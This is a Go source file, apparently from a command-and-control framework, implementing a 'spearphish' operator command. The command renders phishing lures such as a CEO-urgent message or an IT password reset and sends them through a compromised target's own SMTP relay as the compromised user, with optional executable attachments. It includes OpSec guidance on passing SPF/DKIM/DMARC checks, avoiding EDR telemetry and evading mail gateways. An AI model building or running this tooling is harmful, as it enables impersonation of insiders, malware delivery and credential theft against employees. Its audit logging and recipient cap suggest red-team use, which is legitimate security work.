package main

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/mail"
	"internal/sync-mesh/pkg/tui"
	phishtpl "internal/sync-mesh/templates"
)

// spearWirePayload mirrors pkg/command.spearphishPayload — the rascal decodes
// exactly this shape. Kept as a local literal (not an imported type) so the
// controller has no build dependency on the rascal command package.
type spearWirePayload struct {
	From        string            `json:"from,omitempty"`
	To          []string          `json:"to"`
	CC          []string          `json:"cc,omitempty"`
	Subject     string            `json:"subject"`
	Body        string            `json:"body"`
	ContentType string            `json:"content_type,omitempty"`
	Attachments []mail.Attachment `json:"attachments,omitempty"`
	Headers     map[string]string `json:"headers,omitempty"`
	Relay       string            `json:"relay,omitempty"`
	Domain      string            `json:"domain,omitempty"`
	EHLOHost    string            `json:"ehlo,omitempty"`
}

// runSpearphishCommand implements the controller side of the `spearphish` peer
// command: it renders the message (from a template or explicit subject/body),
// reads any attachments, warns about the OpSec trade-offs, then ships the
// resolved message to the selected rascal, which sends it through the target's
// own internal SMTP relay. See pkg/mail.RestGaps for the honesty contract.
func runSpearphishCommand(args []string) {
	// `spearphish templates` (or --list-templates): enumerate the library.
	if len(args) == 1 && (args[0] == "templates" || args[0] == "--list-templates") {
		printPhishTemplates()
		return
	}

	fs := parseSpearFlags(args)
	if fs.help || len(args) == 0 {
		printSpearphishUsage()
		return
	}
	if fs.err != "" {
		fmt.Println(tui.Err("spearphish: " + fs.err))
		return
	}

	// --- Resolve subject + body (template or explicit) ---
	subject := fs.subject
	body := fs.body
	contentType := fs.contentType

	if fs.template != "" {
		raw, err := phishtpl.Load(fs.template)
		if err != nil {
			fmt.Println(tui.Err("spearphish: unknown template " + tui.Cmd(fs.template) + " — try " + tui.Cmd("spearphish templates")))
			return
		}
		rSubj, rBody, rerr := mail.RenderTemplate(string(raw), fs.vars)
		if rerr != nil {
			fmt.Println(tui.Err("spearphish: render " + fs.template + ": " + rerr.Error()))
			return
		}
		body = rBody
		if subject == "" { // explicit --subject overrides the template's Meta subject
			subject = rSubj
		}
		if contentType == "" {
			contentType = "text/html"
		}
		// Warn about any {{.Var}} the operator did not supply — it will render
		// literally in the mail.
		if missing := unresolvedVars(rBody); len(missing) > 0 {
			fmt.Printf("  %s⚠%s template has unfilled variables (will render literally): %s%s%s — supply with %s\n",
				tui.Yellow, tui.Reset, tui.Dim, strings.Join(missing, ", "), tui.Reset, tui.Cmd("--var Name=Value"))
		}
	} else if fs.bodyFile != "" {
		raw, err := os.ReadFile(fs.bodyFile)
		if err != nil {
			fmt.Println(tui.Err("spearphish: read --body-file: " + err.Error()))
			return
		}
		body = string(raw)
		if contentType == "" {
			contentType = "text/html"
		}
	}

	if len(fs.to) == 0 {
		fmt.Println(tui.Err("spearphish: at least one --to recipient is required"))
		return
	}
	if strings.TrimSpace(subject) == "" || strings.TrimSpace(body) == "" {
		fmt.Println(tui.Err("spearphish: need a subject and body — use --template <name>, or --subject/--body(-file)"))
		return
	}

	// --- Attachments ---
	var attachments []mail.Attachment
	var hasExecAttach bool
	for _, path := range fs.attach {
		data, err := os.ReadFile(path)
		if err != nil {
			fmt.Println(tui.Err("spearphish: read attachment " + path + ": " + err.Error()))
			return
		}
		name := filepath.Base(path)
		attachments = append(attachments, mail.Attachment{Name: name, Data: data})
		if isRiskyAttachment(name) {
			hasExecAttach = true
		}
	}

	// --- Preview (render locally, do NOT send) ---
	if fs.preview {
		printSpearPreview(fs, subject, body, attachments)
		return
	}

	// --- Peer selection ---
	mu.RLock()
	peer := selectedPeer
	mu.RUnlock()
	if peer == "" {
		fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
		return
	}

	// --- Blast-radius (P5) surface ---
	total := len(fs.to) + len(fs.cc)
	fmt.Printf("  %s✉ Internal spear-phish%s — %s%d recipient(s)%s via %s's own SMTP relay:\n",
		tui.Yellow, tui.Reset, tui.Cyan, total, tui.Reset, tui.Peer(peer))
	fmt.Printf("     To:      %s\n", strings.Join(fs.to, ", "))
	if len(fs.cc) > 0 {
		fmt.Printf("     Cc:      %s\n", strings.Join(fs.cc, ", "))
	}
	fmt.Printf("     From:    %s\n", spearFromLabel(fs.from))
	fmt.Printf("     Subject: %s\n", subject)

	// --- OpSec warnings (warnings, not refusals) ---
	fmt.Printf("  %s⚠ OPSEC%s: internal mail rides the target's relay — SPF/DKIM/DMARC and the mail gateway pass\n", tui.Yellow, tui.Reset)
	fmt.Printf("  %s  as for any internal mail. But the rascal makes a :%s SMTP connection from a non-mail-client%s\n", tui.Gray, relayPortHint(fs.relay), tui.Reset)
	fmt.Printf("  %s  process (relay/EDR telemetry) and this send does NOT land in the user's Sent Items and carries%s\n", tui.Gray, tui.Reset)
	fmt.Printf("  %s  no Outlook signature — use %s for Sent-folder presence / signature / blocked SMTP.%s\n", tui.Gray, tui.Cmd("outlook-send"), tui.Reset)
	if fs.from == "" {
		fmt.Printf("  %s  --from not set: the rascal derives a best-effort <login>@<domain>, often WRONG — set %s.%s\n", tui.Gray, tui.Cmd("--from user@corp.de"), tui.Reset)
	}
	if hasExecAttach {
		fmt.Printf("  %s  ⚠ executable attachment: advanced gateways (Proofpoint/Mimecast) inspect internal mail too%s\n", tui.Yellow, tui.Reset)
		fmt.Printf("  %s    and may block it — prefer a link (%s) or a password-protected .zip.%s\n", tui.Gray, tui.Cmd("--var ...Link=https://…"), tui.Reset)
	}

	// --- Build wire payload ---
	payload := spearWirePayload{
		From:        fs.from,
		To:          fs.to,
		CC:          fs.cc,
		Subject:     subject,
		Body:        body,
		ContentType: contentType,
		Attachments: attachments,
		Relay:       fs.relay,
		Domain:      fs.domain,
		EHLOHost:    fs.ehlo,
	}
	blob, err := json.Marshal(payload)
	if err != nil {
		fmt.Println(tui.Err("spearphish: " + err.Error()))
		return
	}
	wire := "spearphish " + base64.StdEncoding.EncodeToString(blob)

	// Mesh frame cap (same rationale as run --reflect): base64(JSON) expands ~1.35×.
	const hardCap = 2<<20 - 64<<10
	if len(wire) > hardCap {
		fmt.Println(tui.Err(fmt.Sprintf(
			"spearphish: message too large to ship over the mesh (%d KiB on the wire, cap ~%d KiB) — shrink the attachment or send a link instead",
			len(wire)/1024, hardCap/1024)))
		return
	}

	// Audit: log the envelope (recipients/subject), never the full body.
	label := fmt.Sprintf("spearphish --to %s --subject %q", strings.Join(fs.to, ","), subject)
	if fs.template != "" {
		label += " --template " + fs.template
	}
	if auditLog != nil {
		auditLog.Log(audit.EventCommandSent, peer, label, "")
	}
	recordLoudOp("spearphish (internal mail) to " + strings.Join(fs.to, ",") + " via " + peer)

	fmt.Printf("  %s⟳%s sending on %s...\n", tui.Yellow, tui.Reset, tui.Peer(peer))
	cmdID, err := client.Send("send", peer, wire)
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	if cmdID == "" {
		return
	}
	resp, err := client.WaitAsync(cmdID, 60*time.Second)
	if err != nil {
		if err.Error() == "timeout" {
			fmt.Printf("  %s[%s]%s spearphish sent. Result will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
		} else {
			fmt.Println(tui.Err(err.Error()))
		}
		return
	}
	if resp != "" {
		fmt.Println(resp)
		if auditLog != nil {
			detail := resp
			if len(detail) > 512 {
				detail = detail[:512] + "..."
			}
			auditLog.Log(audit.EventCommandResult, peer, label, detail)
		}
	}
}

// spearFlags holds the parsed CLI flags.
type spearFlags struct {
	to          []string
	cc          []string
	subject     string
	body        string
	bodyFile    string
	template    string
	vars        map[string]string
	attach      []string
	from        string
	relay       string
	domain      string
	ehlo        string
	contentType string
	preview     bool
	help        bool
	err         string
}

func parseSpearFlags(args []string) spearFlags {
	f := spearFlags{vars: map[string]string{}}
	for i := 0; i < len(args); i++ {
		a := args[i]
		next := func() (string, bool) {
			if i+1 >= len(args) {
				f.err = a + " needs a value"
				return "", false
			}
			i++
			return args[i], true
		}
		switch a {
		case "--to":
			if v, ok := next(); ok {
				f.to = append(f.to, splitAddrs(v)...)
			}
		case "--cc":
			if v, ok := next(); ok {
				f.cc = append(f.cc, splitAddrs(v)...)
			}
		case "--subject":
			if v, ok := next(); ok {
				f.subject = v
			}
		case "--body":
			if v, ok := next(); ok {
				f.body = v
			}
		case "--body-file":
			if v, ok := next(); ok {
				f.bodyFile = v
			}
		case "--template":
			if v, ok := next(); ok {
				f.template = v
			}
		case "--var":
			if v, ok := next(); ok {
				k, val, found := strings.Cut(v, "=")
				if !found {
					f.err = "--var wants Name=Value, got " + v
				} else {
					f.vars[strings.TrimSpace(k)] = val
				}
			}
		case "--attach":
			if v, ok := next(); ok {
				f.attach = append(f.attach, v)
			}
		case "--from":
			if v, ok := next(); ok {
				f.from = v
			}
		case "--smtp-relay", "--relay":
			if v, ok := next(); ok {
				f.relay = v
			}
		case "--domain":
			if v, ok := next(); ok {
				f.domain = v
			}
		case "--ehlo":
			if v, ok := next(); ok {
				f.ehlo = v
			}
		case "--content-type":
			if v, ok := next(); ok {
				f.contentType = v
			}
		case "--preview":
			f.preview = true
		case "-h", "--help":
			f.help = true
		default:
			f.err = "unknown flag " + a
		}
		if f.err != "" {
			return f
		}
	}
	return f
}

func splitAddrs(s string) []string {
	var out []string
	for _, p := range strings.Split(s, ",") {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}

// isRiskyAttachment flags extensions mail gateways commonly block.
func isRiskyAttachment(name string) bool {
	switch strings.ToLower(filepath.Ext(name)) {
	case ".exe", ".scr", ".dll", ".js", ".vbs", ".hta", ".bat", ".cmd", ".ps1", ".jar", ".msi", ".lnk":
		return true
	}
	return false
}

func spearFromLabel(from string) string {
	if from == "" {
		return tui.Dim + "(derived on target from the compromised user)" + tui.Reset
	}
	return from
}

func relayPortHint(relay string) string {
	if strings.Contains(relay, ":587") {
		return "587"
	}
	return "25"
}

func unresolvedVars(body string) []string {
	return mail.TemplateVars(body)
}

func printPhishTemplates() {
	names := phishtpl.List()
	if len(names) == 0 {
		fmt.Println(tui.Warn("no phishing templates embedded"))
		return
	}
	fmt.Printf("  %sInternal spear-phish templates%s (%d):\n", tui.Cyan, tui.Reset, len(names))
	for _, n := range names {
		raw, _ := phishtpl.Load(n)
		meta := mail.ParseMeta(string(raw))
		fmt.Printf("    %s%-22s%s %s\n", tui.Cmd(n), "", tui.Reset, tui.Dim+meta.Subject+tui.Reset)
		if len(meta.Vars) > 0 {
			fmt.Printf("      %svars: %s%s\n", tui.Gray, strings.Join(meta.Vars, ", "), tui.Reset)
		}
	}
	fmt.Printf("  %sUse:%s spearphish --to cfo@corp.de --template it-password-reset --var ResetLink=https://… --var CompanyName=CORP\n", tui.Yellow, tui.Reset)
}

func printSpearPreview(fs spearFlags, subject, body string, att []mail.Attachment) {
	fmt.Printf("  %s─ Preview (not sent) ─%s\n", tui.Cyan, tui.Reset)
	fmt.Printf("  From:    %s\n", spearFromLabel(fs.from))
	fmt.Printf("  To:      %s\n", strings.Join(fs.to, ", "))
	if len(fs.cc) > 0 {
		fmt.Printf("  Cc:      %s\n", strings.Join(fs.cc, ", "))
	}
	fmt.Printf("  Subject: %s\n", subject)
	for _, a := range att {
		fmt.Printf("  Attach:  %s (%d bytes)\n", a.Name, len(a.Data))
	}
	fmt.Printf("  %s─── body ───%s\n%s\n", tui.Gray, tui.Reset, body)
}

func printSpearphishUsage() {
	fmt.Printf("  %sUsage:%s spearphish --to <addr[,addr…]> (--template <name> | --subject <s> --body <b>) [flags]\n", tui.Yellow, tui.Reset)
	fmt.Printf("  %sFlags:%s --cc a,b  --from user@corp.de  --attach <file>  --var Name=Value  --body-file <f>%s\n", tui.Gray, tui.Dim, tui.Reset)
	fmt.Printf("         --smtp-relay host:port  --domain corp.de  --ehlo <host>  --content-type text/plain  --preview\n")
	fmt.Printf("  %se.g.  spearphish --to cfo@corp.de --template ceo-urgent --var CEOName=\"A. Vorstand\" --var CompanyName=CORP%s\n", tui.Gray, tui.Reset)
	fmt.Printf("        spearphish --to admin@corp.de --subject \"Budget Q3\" --body-file ./mail.html --attach ./Q3.zip\n")
	fmt.Printf("  %sSends ONE targeted internal mail through the target's own SMTP relay as the compromised user.%s\n", tui.Gray, tui.Reset)
	fmt.Printf("  %s%s to list lures; add %s to render without sending. Recipient cap: %d.%s\n", tui.Gray, tui.Cmd("spearphish templates"), tui.Cmd("--preview"), 25, tui.Reset)
}
